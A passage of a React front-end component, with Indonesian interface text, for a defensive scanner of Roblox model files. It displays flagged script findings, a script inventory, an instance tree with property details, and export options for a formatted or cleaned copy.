                Temuan Scanner ({report.findings.length})
              </h2>
              {report.findings.length === 0 ? (
                <p className="mt-3 text-[13px] leading-relaxed text-neutral-600">
                  Tidak ada pola mencurigakan yang dikenal di{" "}
                  {doc.scriptCount} script model ini.
                </p>
              ) : (
                <div className="mt-4 space-y-3">
                  {report.findings.map((finding, idx) => (
                    <button
                      key={`${finding.instanceId}-${finding.patternId}-${idx}`}
                      type="button"
                      onClick={() => selectAndReveal(finding.instanceId)}
                      className="block w-full rounded-xl border-2 border-neutral-300 bg-white p-4 text-left transition-colors hover:border-[#0369a1]"
                    >
                      <span className="flex flex-wrap items-center gap-2">
                        <span
                          className={`rounded-full border-2 border-[#171717] px-2 py-px font-mono text-[10px] font-bold ${SEVERITY_CHIP[finding.severity]}`}
                        >
                          {SEVERITY_LABEL[finding.severity]}
                        </span>
                        <span className="text-sm font-extrabold text-neutral-950">
                          {finding.title}
                        </span>
                      </span>
                      <span className="mt-1 block break-all font-mono text-[11px] text-neutral-500">
                        {finding.path} [{finding.className}]
                        {finding.line !== null && ` · baris ${finding.line}`}
                      </span>
                      {finding.excerpt && (
                        <code className="mt-2 block overflow-x-auto whitespace-pre rounded-lg bg-[#171717] px-3 py-2 font-mono text-[11px] text-[#faf6ee]">
                          {finding.excerpt}
                        </code>
                      )}
                      <span className="mt-2 block text-xs leading-relaxed text-neutral-600">
                        {finding.explanation}
                      </span>
                    </button>
                  ))}
                </div>
              )}

              <h3 className="mt-6 font-mono text-xs font-bold uppercase tracking-widest text-neutral-600">
                Inventaris script ({report.scripts.length})
              </h3>
              {report.scripts.length === 0 ? (
                <p className="mt-2 text-[13px] text-neutral-600">
                  Model ini tidak punya Script/LocalScript/ModuleScript sama
                  sekali.
                </p>
              ) : (
                <ul className="mt-2 divide-y divide-neutral-200">
                  {report.scripts.map((script) => (
                    <li key={script.instanceId}>
                      <button
                        type="button"
                        onClick={() => selectAndReveal(script.instanceId)}
                        className="flex w-full flex-wrap items-center gap-2 py-2 text-left text-[13px] hover:text-[#0369a1]"
                      >
                        <span className="rounded border border-[#171717] bg-[#171717] px-1.5 py-px font-mono text-[10px] font-bold text-[#faf6ee]">
                          {script.className}
                        </span>
                        <span className="min-w-0 flex-1 truncate font-bold text-neutral-900">
                          {script.path}
                        </span>
                        <span className="font-mono text-[11px] text-neutral-500">
                          {script.sourceLines} baris
                        </span>
                        {script.worstSeverity ? (
                          <span
                            className={`rounded-full border-2 border-[#171717] px-2 py-px font-mono text-[10px] font-bold ${SEVERITY_CHIP[script.worstSeverity]}`}
                          >
                            {script.findingCount} temuan
                          </span>
                        ) : (
                          <span className="rounded-full border-2 border-[#171717] bg-emerald-300 px-2 py-px font-mono text-[10px] font-bold text-neutral-950">
                            bersih
                          </span>
                        )}
                      </button>
                    </li>
                  ))}
                </ul>
              )}
            </section>

            {/* Inspector: tree + detail */}
            <section className="mt-8 grid grid-cols-1 gap-8 lg:grid-cols-12">
              <div className="crest-panel p-6 lg:col-span-7">
                <h2 className="flex items-center gap-2 text-lg font-black tracking-tight text-[#0369a1]">
                  <ListTree className="h-5 w-5" />
                  Tree Instance
                </h2>
                <div className="relative mt-4">
                  <Search className="pointer-events-none absolute left-3 top-1/2 h-4 w-4 -translate-y-1/2 text-neutral-400" />
                  <input
                    type="search"
                    value={query}
                    onChange={(e) => setQuery(e.target.value)}
                    placeholder="Cari nama atau class, mis. Script / Meja"
                    className="w-full rounded-xl border-2 border-[#171717] bg-white py-2.5 pl-9 pr-4 text-[13px] text-neutral-950 placeholder:text-neutral-400 focus:outline-none focus:ring-2 focus:ring-[#38bdf8]"
                  />
                </div>
                <div className="mt-4 max-h-[560px] overflow-auto pr-1">
                  {searchResults ? (
                    searchResults.length === 0 ? (
                      <p className="py-6 text-center text-[13px] text-neutral-500">
                        Tidak ada instance yang cocok dengan “{query}”.
                      </p>
                    ) : (
                      <div>
                        <p className="mb-2 font-mono text-[11px] text-neutral-500">
                          {searchResults.length} hasil
                          {searchResults.length === 200 && " (dibatasi 200)"} —
                          klik buat lihat detail di tree
                        </p>
                        {searchResults.map((inst) => (
                          <button
                            key={inst.id}
                            type="button"
                            onClick={() => {
                              selectAndReveal(inst.id);
                              setQuery("");
                            }}
                            className="flex w-full items-center gap-2 rounded-lg px-2 py-1.5 text-left text-[13px] hover:bg-[#e8e2d4]/70"
                          >
                            <span className="min-w-0 flex-1 truncate">
                              <span className="font-bold text-neutral-900">
                                {inst.name.trim() ? inst.name : inst.className}
                              </span>{" "}
                              <span className="font-mono text-[11px] text-neutral-500">
                                {inst.path}
                              </span>
                            </span>
                            <span className="shrink-0 rounded border border-neutral-300 bg-white px-1.5 py-px font-mono text-[10px] font-bold text-neutral-500">
                              {inst.className}
                            </span>
                            {flaggedSet.has(inst.id) && (
                              <TriangleAlert className="h-3.5 w-3.5 shrink-0 text-rose-700" />
                            )}
                          </button>
                        ))}
                      </div>
                    )
                  ) : (
                    doc.instances.map((inst) => (
                      <TreeNode
                        key={inst.id}
                        instance={inst}
                        depth={0}
                        expanded={expanded}
                        selectedId={selectedId}
                        flagged={flaggedSet}
                        onToggle={toggleExpand}
                        onSelect={setSelectedId}
                      />
                    ))
                  )}
                </div>
              </div>

              <div className="crest-panel h-fit p-6 lg:col-span-5">
                <h2 className="text-lg font-black tracking-tight text-[#0369a1]">
                  Detail Instance
                </h2>
                {selected ? (
                  <div className="mt-4">
                    <p className="break-all text-base font-extrabold text-neutral-950">
                      {selected.name.trim() ? selected.name : selected.className}
                    </p>
                    <p className="mt-1 break-all font-mono text-[11px] leading-relaxed text-neutral-500">
                      Class: {selected.className}
                      {selected.referent && ` · referent: ${selected.referent}`}
                      <br />
                      {selected.path}
                    </p>

                    <h3 className="mt-5 font-mono text-xs font-bold uppercase tracking-widest text-neutral-600">
                      Properties ({selected.properties.length})
                    </h3>
                    {selected.properties.length === 0 ? (
                      <p className="mt-2 text-[13px] text-neutral-600">
                        Tidak ada property tersimpan (semua default).
                      </p>
                    ) : (
                      <div className="mt-2 max-h-72 overflow-auto rounded-xl border border-neutral-300">
                        <table className="w-full text-left text-xs">
                          <tbody className="divide-y divide-neutral-200">
                            {selected.properties
                              .filter((prop) => prop.name !== "Source")
                              .map((prop, idx) => (
                                <tr key={`${prop.name}-${idx}`} className="bg-white">
                                  <td className="px-3 py-2 align-top font-mono font-bold text-neutral-800">
                                    {prop.name}
                                    <span className="block font-normal text-neutral-400">
                                      {prop.type}
                                    </span>
                                  </td>
                                  <td className="break-all px-3 py-2 align-top font-mono text-neutral-700">
                                    {prop.value.length > 300
                                      ? `${prop.value.slice(0, 300)}… (${prop.value.length} karakter)`
                                      : prop.value || "—"}
                                  </td>
                                </tr>
                              ))}
                          </tbody>
                        </table>
                      </div>
                    )}

                    {selected.scriptSource !== null && (
                      <>
                        <h3 className="mt-5 font-mono text-xs font-bold uppercase tracking-widest text-neutral-600">
                          Source (tidak dijalankan, cuma ditampilkan)
                        </h3>
                        <pre className="mt-2 max-h-80 overflow-auto whitespace-pre rounded-xl bg-[#171717] p-4 font-mono text-[11px] leading-relaxed text-[#faf6ee]">
                          {selected.scriptSource || "-- (source kosong)"}
                        </pre>
                      </>
                    )}
                  </div>
                ) : (
                  <p className="mt-3 text-[13px] text-neutral-600">
                    Klik instance di tree buat lihat property-nya.
                  </p>
                )}
              </div>
            </section>

            {/* Export */}
            <section className="crest-panel mt-8 p-6">
              <h2 className="flex items-center gap-2 text-lg font-black tracking-tight text-[#0369a1]">
                <Download className="h-5 w-5" />
                Export
              </h2>
              <div className="mt-4 flex flex-wrap gap-3">
                <button
                  type="button"
                  onClick={() =>
                    downloadText(`${baseName}.formatted.rbxmx`, formatRbxmx(doc))
                  }
                  className="crest-btn px-4 py-2.5 text-xs"
                >
                  <Download className="h-4 w-4" />
                  Download terformat rapi
                </button>
                <button
                  type="button"
                  disabled={report.flaggedInstanceIds.length === 0}
                  onClick={() => {
                    const cleaned = removeFlaggedScripts(
                      doc,
                      report.flaggedInstanceIds,
                    );
                    downloadText(`${baseName}.cleaned.rbxmx`, cleaned.xml);
                  }}
                  className="crest-btn crest-btn-dark px-4 py-2.5 text-xs"
                >
                  <Eraser className="h-4 w-4" />
                  Download dibersihkan ({report.flaggedInstanceIds.length}{" "}
                  script ter-flag dibuang)
                </button>
              </div>
              <div className="mt-4 space-y-2 text-xs leading-relaxed text-neutral-600">
                <p>
                  <strong>Terformat rapi:</strong> indentasi XML dirapikan,
                  isi teks dan Source script tidak berubah satu byte pun.
                </p>
                <p>
                  <strong>Dibersihkan:</strong> salinan tanpa script yang
                  punya temuan BAHAYA/HATI-HATI. Uji dulu di Studio sebelum
                  dipakai beneran — model bisa saja bergantung pada script itu,
                  dan property Ref yang menunjuk script terbuang akan
                  menggantung apa adanya.
                </p>
              </div>
            </section>
          </>
        )}
        </>
        )}
      </main>
    </div>
  );
}
